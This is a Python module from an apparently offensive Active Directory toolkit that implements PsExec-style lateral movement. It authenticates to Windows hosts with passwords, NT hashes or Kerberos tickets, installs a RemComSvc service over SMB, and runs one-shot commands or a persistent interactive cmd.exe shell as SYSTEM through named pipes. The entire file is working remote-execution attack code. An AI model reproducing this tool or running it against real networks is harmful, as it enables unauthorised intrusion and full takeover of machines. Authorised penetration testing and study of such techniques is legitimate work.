"""PSEXEC-style command execution (lateral.psexec, DESIGN.md §9 P2 "lateral
movement v1") *and* the interactive `froot psexec` shell (cli/shells.py).
Installs Impacket's own RemComSvc (impacket.examples.remcomsvc/
serviceinstall — the same helper Impacket's own psexec.py and
secretsdump.py's "exec a command and grab the hashes" paths build on) as a
real Windows service and drives its three named pipes (stdin/stdout/
stderr).

Two usage modes, both built on `_install_and_announce()`:
  - `exec(command)` — one-shot: runs exactly one process, buffers its
    stdout/stderr (`_PipeReader`), connects and immediately closes stdin
    (there's nothing to type), blocks for the reply, uninstalls the
    service. Backs the `lateral.psexec` Module.
  - `open_shell()`/`send_line()`/`close_shell()` — a real persistent
    `cmd.exe` session: the service/process is started once and stays
    alive, `send_line()` writes each typed line into the still-open stdin
    pipe, output streams to stdout *immediately* as it arrives via
    `_ShellOutputPipe` background threads (no polling/sleep — a first cut
    that slept-then-drained after every line was unusably slow), and
    `close_shell()` closes stdin (EOF, so cmd.exe exits on its own) before
    reading the final reply and uninstalling. Backs `froot psexec`, and is
    deliberately as close as possible to Impacket's own interactive
    psexec.py (RemoteStdOutPipe/RemoteStdErrPipe print as data arrives,
    fully decoupled from the input loop; the "LastDataSent" echo filter
    is the same reason stdin is a redirected pipe, not a real console, so
    cmd.exe reflects back exactly what we just wrote to it).

Runs as SYSTEM (RemComSvc is a service), unlike wmiexec/dcomexec which run
as the authenticated user — the same tradeoff Impacket's own psexec.py vs.
wmiexec.py documents, and noisier (a real service gets created/started/
deleted, each a 7045/7036 event).
"""
from __future__ import annotations

import os
import random
import string
import sys
import time
from dataclasses import dataclass
from threading import Thread
from typing import Optional

from froot.domains.ad.proto.auth import AuthContext

try:
    from impacket import smb
    from impacket.dcerpc.v5 import transport
    from impacket.examples import remcomsvc, serviceinstall
    from impacket.smbconnection import SMBConnection
    from impacket.structure import Structure
except ImportError:  # pragma: no cover - exercised only when impacket is absent
    transport = serviceinstall = remcomsvc = SMBConnection = Structure = smb = None


class PsexecError(Exception):
    pass


@dataclass
class ExecResult:
    output: str
    error_code: int
    return_code: int


if Structure is not None:  # guarded: Structure is None only when impacket is missing

    class _RemComMessage(Structure):
        structure = (
            ("Command", '4096s=""'),
            ("WorkingDir", '260s=""'),
            ("Priority", "<L=0x20"),
            ("ProcessID", "<L=0x01"),
            ("Machine", '260s=""'),
            ("NoWait", "<L=0"),
        )

    class _RemComResponse(Structure):
        structure = (
            ("ErrorCode", "<L=0"),
            ("ReturnCode", "<L=0"),
        )

RemComSTDOUT = "RemCom_stdout"
RemComSTDIN = "RemCom_stdin"
RemComSTDERR = "RemCom_stderr"


def _open_reader_connection(rpctransport, pipe: str):
    """Shared by _PipeReader/_ShellOutputPipe: a fresh SMB connection to
    read one RemCom pipe on, the same way Impacket's own psexec.py Pipes
    base class does — one connection per pipe, separate from the main
    control connection, so a blocking read on stdout doesn't stall stdin
    writes or the main-pipe response."""
    base = rpctransport.get_smb_connection()
    server = SMBConnection(
        base.getRemoteName(), base.getRemoteHost(),
        sess_port=rpctransport.get_dport(), preferredDialect=base.getDialect(),
    )
    user, passwd, domain, lm, nt, aes_key, tgt, tgs = rpctransport.get_credentials()
    if rpctransport.get_kerberos():
        server.kerberosLogin(user, passwd, domain, lm, nt, aes_key, kdcHost=rpctransport.get_kdcHost(), TGT=tgt, TGS=tgs)
    else:
        server.login(user, passwd, domain, lm, nt)
    tid = server.connectTree("IPC$")
    server.waitNamedPipe(tid, pipe)
    fid = server.openFile(tid, pipe, smb.FILE_READ_DATA, creationOption=0x40, fileAttributes=0x80)
    server.setTimeout(1000000)
    return server, tid, fid


class _PipeReader(Thread):
    """Drains one RemCom stdout/stderr named pipe into `buffer` — used by
    the one-shot exec(), where nothing needs to see output until the
    command has already finished. Daemon thread: nothing waits on it past
    a short join() in PsexecClient.exec()."""

    def __init__(self, rpctransport, pipe: str, buffer: list) -> None:
        super().__init__(daemon=True)
        self._rpctransport = rpctransport
        self._pipe = pipe
        self._buffer = buffer

    def run(self) -> None:
        try:
            server, tid, fid = _open_reader_connection(self._rpctransport, self._pipe)
            while True:
                data = server.readFile(tid, fid, 0, 1024)
                if not data:
                    break
                self._buffer.append(data)
        except Exception:
            pass  # the pipe closing when the remote process exits looks like any other read error here


class _ShellOutputPipe(Thread):
    """Drains one RemCom stdout/stderr named pipe for the INTERACTIVE
    shell (`froot psexec`) by printing straight to stdout the instant data
    arrives — no buffering, no polling delay. This is what makes the shell
    fast: Impacket's own interactive psexec.py works the same way
    (RemoteStdOutPipe/RemoteStdErrPipe each run their own blocking read
    loop and print immediately), fully decoupled from however long the
    operator takes between typed commands.

    `last_sent` is a 1-item list shared with send_line() — RemCom's
    cmd.exe treats its stdin as a redirected pipe rather than a real
    console, so it reflects back exactly what we just wrote to it before
    any real output; the first chunk that matches verbatim is swallowed
    rather than printed (Impacket's own "LastDataSent" trick)."""

    def __init__(self, rpctransport, pipe: str, last_sent: list) -> None:
        super().__init__(daemon=True)
        self._rpctransport = rpctransport
        self._pipe = pipe
        self._last_sent = last_sent

    def run(self) -> None:
        try:
            server, tid, fid = _open_reader_connection(self._rpctransport, self._pipe)
            while True:
                try:
                    data = server.readFile(tid, fid, 0, 1024)
                except Exception:
                    break
                if not data:
                    break
                if self._last_sent[0] and data == self._last_sent[0]:
                    self._last_sent[0] = b""
                    continue
                sys.stdout.write(data.decode(errors="replace"))
                sys.stdout.flush()
        except Exception:
            pass


class PsexecClient:
    def __init__(self, target: str, auth: AuthContext, *, port: int = 445, service_name: Optional[str] = None) -> None:
        if transport is None:
            raise PsexecError("the 'impacket' package is required for exec support — pip install impacket")
        self.target = target
        self.auth = auth
        self.port = port
        self.service_name = service_name
        self._rpctransport = None
        self._smb = None
        # Only ever populated by open_shell(), consumed by send_line()/close_shell().
        self._install = None
        self._tid = None
        self._fid_main = None
        self._stdin_fid = None
        self._stdout_pipe = None
        self._stderr_pipe = None
        self._last_sent: Optional[list] = None

    def connect(self) -> "PsexecClient":
        host = self.auth.dc_ip or self.target
        self._rpctransport = transport.DCERPCTransportFactory(rf"ncacn_np:{host}[\pipe\svcctl]")
        self._rpctransport.set_dport(self.port)
        self._rpctransport.setRemoteHost(host)
        if hasattr(self._rpctransport, "set_credentials"):
            self._rpctransport.set_credentials(
                self.auth.username, self.auth.password or "", self.auth.domain,
                self.auth.lm_hash, self.auth.nt_hash_only, self.auth.aes_key or "",
            )
        self._rpctransport.set_kerberos(self.auth.use_kerberos, self.auth.dc_ip)

        dce = self._rpctransport.get_dce_rpc()
        try:
            dce.connect()
        except Exception as exc:
            raise PsexecError(f"SVCCTL connect failed: {exc}") from exc
        # Deliberately not disconnecting `dce` here (unlike smbexec_client.py,
        # which has no further use for its own dce/SCMR handle) — Impacket's
        # own psexec.py never does either: `SMBTransport.disconnect()` zeroes
        # out the transport's *own* SMB connection when it owns it
        # (`self.__smb_connection = 0`), so a premature disconnect() here
        # left get_smb_connection() returning the int 0 instead of a real
        # connection, breaking the setTimeout() call below.

        self._smb = self._rpctransport.get_smb_connection()
        self._smb.setTimeout(100000)
        return self

    def exec(self, command: str) -> ExecResult:
        if self._smb is None:
            raise PsexecError("not connected — call connect() first")

        install, tid, fid_main, stdin_pipe_name = self._install_and_announce(command)
        stdout_buf: list[bytes] = []
        stderr_buf: list[bytes] = []
        stdout_pipe = _PipeReader(self._rpctransport, self._out_pipe_name(stdin_pipe_name, RemComSTDOUT), stdout_buf)
        stderr_pipe = _PipeReader(self._rpctransport, self._out_pipe_name(stdin_pipe_name, RemComSTDERR), stderr_buf)
        stdout_pipe.start()
        stderr_pipe.start()

        error_code = return_code = 0
        try:
            # RemComSvc also creates a stdin pipe and (per Impacket's own
            # psexec.py RemoteStdInPipe) blocks internally until something
            # connects to it, before it ever runs the command or replies on
            # the main pipe — without this, readNamedPipe() below hangs
            # forever. There's nothing to actually send (one-shot exec, no
            # interactive input), so connect and immediately close it —
            # that alone unblocks RemComSvc, and closing promptly also
            # signals EOF to any remote read of stdin.
            self._connect_and_close_stdin(tid, stdin_pipe_name)
            ans = self._smb.readNamedPipe(tid, fid_main, 8)

            stdout_pipe.join(timeout=5)
            stderr_pipe.join(timeout=5)

            if ans:
                reply = _RemComResponse(ans)
                error_code, return_code = reply["ErrorCode"], reply["ReturnCode"]
        finally:
            install.uninstall()

        output = b"".join(stdout_buf + stderr_buf).decode(errors="replace")
        return ExecResult(output=output, error_code=error_code, return_code=return_code)

    # -- interactive shell (`froot psexec`, cli/shells.py) -----------------
    def open_shell(self, shell: str = "cmd.exe") -> None:
        """Start RemComSvc running `shell` as a persistent process, start
        the live stdout/stderr printer threads, and connect (but don't
        close) its stdin pipe, ready for send_line(). Unlike exec(),
        nothing reads the main pipe here — that would block until the
        shell process exits, which is exactly what close_shell() waits
        for instead."""
        if self._smb is None:
            raise PsexecError("not connected — call connect() first")
        if self._install is not None:
            raise PsexecError("a shell is already open — call close_shell() first")

        install, tid, fid_main, stdin_pipe_name = self._install_and_announce(shell)
        last_sent = [b""]
        stdout_pipe = _ShellOutputPipe(self._rpctransport, self._out_pipe_name(stdin_pipe_name, RemComSTDOUT), last_sent)
        stderr_pipe = _ShellOutputPipe(self._rpctransport, self._out_pipe_name(stdin_pipe_name, RemComSTDERR), last_sent)
        stdout_pipe.start()
        stderr_pipe.start()

        try:
            self._smb.waitNamedPipe(tid, stdin_pipe_name)
            self._stdin_fid = self._smb.openFile(
                tid, stdin_pipe_name, smb.FILE_WRITE_DATA | smb.FILE_APPEND_DATA,
                creationOption=0x40, fileAttributes=0x80,
            )
        except Exception as exc:
            install.uninstall()
            raise PsexecError(f"could not connect the stdin pipe: {exc}") from exc

        self._install, self._tid, self._fid_main = install, tid, fid_main
        self._stdout_pipe, self._stderr_pipe = stdout_pipe, stderr_pipe
        self._last_sent = last_sent

    def send_line(self, line: str) -> None:
        if self._stdin_fid is None:
            raise PsexecError("no shell open — call open_shell() first")
        data = (line + "\r\n").encode()
        self._last_sent[0] = data
        self._smb.writeFile(self._tid, self._stdin_fid, data)

    def close_shell(self) -> ExecResult:
        if self._install is None:
            raise PsexecError("no shell open — call open_shell() first")
        error_code = return_code = 0
        try:
            if self._stdin_fid is not None:
                try:
                    self._smb.closeFile(self._tid, self._stdin_fid)  # EOF — cmd.exe exits on its own
                except Exception:
                    pass
                self._stdin_fid = None
            ans = self._smb.readNamedPipe(self._tid, self._fid_main, 8)
            self._stdout_pipe.join(timeout=5)
            self._stderr_pipe.join(timeout=5)
            if ans:
                reply = _RemComResponse(ans)
                error_code, return_code = reply["ErrorCode"], reply["ReturnCode"]
        finally:
            self._install.uninstall()
            self._install = self._tid = self._fid_main = None
            self._stdout_pipe = self._stderr_pipe = None
            self._last_sent = None

        return ExecResult(output="", error_code=error_code, return_code=return_code)

    def _install_and_announce(self, command: str):
        """Shared by exec()/open_shell(): install RemComSvc, open the main
        pipe, and send the one RemComMessage that tells it what process to
        run. Returns (install, tid, fid_main, stdin_pipe_name) — callers
        start their own stdout/stderr reader threads afterward (exec()
        wants buffered one-shot reads, open_shell() wants live streaming)
        and handle stdin themselves (exec() closes it immediately,
        open_shell() keeps it open)."""
        install = serviceinstall.ServiceInstall(self._smb, remcomsvc.RemComSvc(), self.service_name or "")
        if install.install() is False:
            raise PsexecError("RemComSvc installation failed (need admin share write + SC_MANAGER_CREATE_SERVICE)")

        tid = self._smb.connectTree("IPC$")
        fid_main = self._open_pipe(tid, r"\RemCom_communicaton", 0x12019F)

        machine = "".join(random.choice(string.ascii_letters) for _ in range(4))
        pid = os.getpid()
        packet = _RemComMessage()
        packet["Machine"] = machine
        packet["Command"] = command
        packet["ProcessID"] = pid

        self._smb.writeNamedPipe(tid, fid_main, packet.getData())
        stdin_pipe_name = rf"\{RemComSTDIN}{machine}{pid}"
        return install, tid, fid_main, stdin_pipe_name

    @staticmethod
    def _out_pipe_name(stdin_pipe_name: str, kind: str) -> str:
        # stdin_pipe_name is `\RemCom_stdin<machine><pid>` — swap the kind
        # prefix rather than re-deriving machine/pid separately.
        suffix = stdin_pipe_name[len(f"\\{RemComSTDIN}"):]
        return rf"\{kind}{suffix}"

    def _connect_and_close_stdin(self, tid, pipe: str) -> None:
        try:
            self._smb.waitNamedPipe(tid, pipe)
            fid = self._smb.openFile(
                tid, pipe, smb.FILE_WRITE_DATA | smb.FILE_APPEND_DATA, creationOption=0x40, fileAttributes=0x80,
            )
            self._smb.closeFile(tid, fid)
        except Exception:
            pass  # best-effort — some RemComSvc builds don't wait on this at all

    def _open_pipe(self, tid, pipe: str, access_mask: int):
        tries = 10
        while tries > 0:
            try:
                self._smb.waitNamedPipe(tid, pipe)
                break
            except Exception:
                tries -= 1
                time.sleep(1)
        else:
            raise PsexecError("RemCom communication pipe never became ready")
        return self._smb.openFile(tid, pipe, access_mask, creationOption=0x40, fileAttributes=0x80)

    def close(self) -> None:
        if self._install is not None:
            # Shell wasn't cleanly closed via close_shell() (e.g. the
            # caller hit an exception or Ctrl-C mid-session) — best-effort
            # cleanup so the service doesn't outlive the run.
            try:
                self._install.uninstall()
            except Exception:
                pass
            self._install = self._tid = self._fid_main = self._stdin_fid = None
            self._stdout_pipe = self._stderr_pipe = self._last_sent = None
        self._smb = None
